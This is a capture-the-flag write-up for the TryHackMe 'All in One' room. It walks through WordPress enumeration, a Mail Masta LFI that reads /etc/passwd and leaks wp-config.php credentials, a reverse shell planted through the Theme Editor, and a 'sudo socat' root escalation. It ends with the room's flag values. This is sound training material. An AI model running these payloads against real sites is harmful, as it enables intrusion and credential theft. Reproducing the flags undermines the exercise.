# All in One — TryHackMe

**Room:** [All in One](https://tryhackme.com/room/allinonemj)  
**Difficulty:** Easy  
**Status:** Done  
**Date:** 2026-12-19  
**Target:** `10.114.186.28`  
**Attacker tun0:** `192.168.132.73`

---

## Summary

Full chain: **WordPress enumeration → Mail Masta LFI → `wp-config.php` leak → WP admin login → Theme Editor RCE (`www-data`) → MySQL private file → SSH as `elyana` → `sudo socat` → root**.

---

## 1. Enumeration

```bash
/gobuster dir -u http://10.114.186.28/ -w /usr/share/wordlists/dirb/common.txt -t 50
gobuster dir -u http://10.114.186.28/wordpress -w /usr/share/wordlists/dirb/common.txt -t 50
```

Found `/wordpress`. WordPress enumeration:

```bash
wpscan --url http://10.114.186.28/wordpress -e u,ap
```

- User: `elyana`
- Plugin: `mail-masta`

---

## 2. LFI in Mail Masta

`mail-masta` has LFI in `count_of_send.php`:

```bash
curl "http://10.114.186.28/wordpress/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=/etc/passwd"
```

Read `wp-config.php` with PHP filter:

```bash
/curl "http://10.114.186.28/wordpress/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=php://filter/convert.base64-encode/resource=/var/www/html/wordpress/wp-config.php"
```

Decode base64 and extract DB credentials:

```
DB_USER: elyana
DB_PASSWORD: H@ckme@123
DB_NAME: wordpress
```

---

## 3. WordPress Admin → RCE

Login at `http://10.114.186.28/wordpress/wp-admin` with `elyana:H@ckme@123`.

Use **Appearance → Theme Editor → 404.php** to upload `php-reverse-shell.php`, then trigger it:

```
http://10.114.186.28/wordpress/?p=99999
```

Listener:

```bash
nc -lvnp 4444
```

Result: reverse shell as `www-data`.

---

## 4. www-data → elyana

Find hidden `elyana` password in MySQL config:

```bash
cat /etc/mysql/conf.d/private.txt
```

SSH and read user flag:

```bash
ssh elyana@10.114.186.28
cat /home/elyana/user.txt
```

`user.txt` is base64-encoded — decode with `base64 -d`.

---

## 5. elyana → root

```bash
/sudo -l
```

```
(ALL) NOPASSWD: /usr/bin/socat
```

Exploit via GTFOBins:

```bash
sudo socat stdin exec:/bin/sh
whoami
cd /root
cat root.txt
```

`root.txt` is also base64-encoded — decode to get the flag.

---

## Flags

| Flag | Value |
|---|---|
| user.txt | `THM{49jg666alb5e76shrusn49jg666alb5e76shrusn}` |
| root.txt | `THM{uen2wigbuem2wigb68sn2lospi868sn2lospi8}` |

![user flag](screenshots/user.png)
![root flag](screenshots/root.png)

---

/## Key Takeaways

- WordPress plugin `mail-masta` LFI → `wp-config.php` leak.
- Reused DB credentials for WP admin.
- Theme Editor for RCE.
- Hidden password in MySQL config for lateral movement.
- `sudo socat` → root via GTFOBins.
- Flags are base64-encoded.
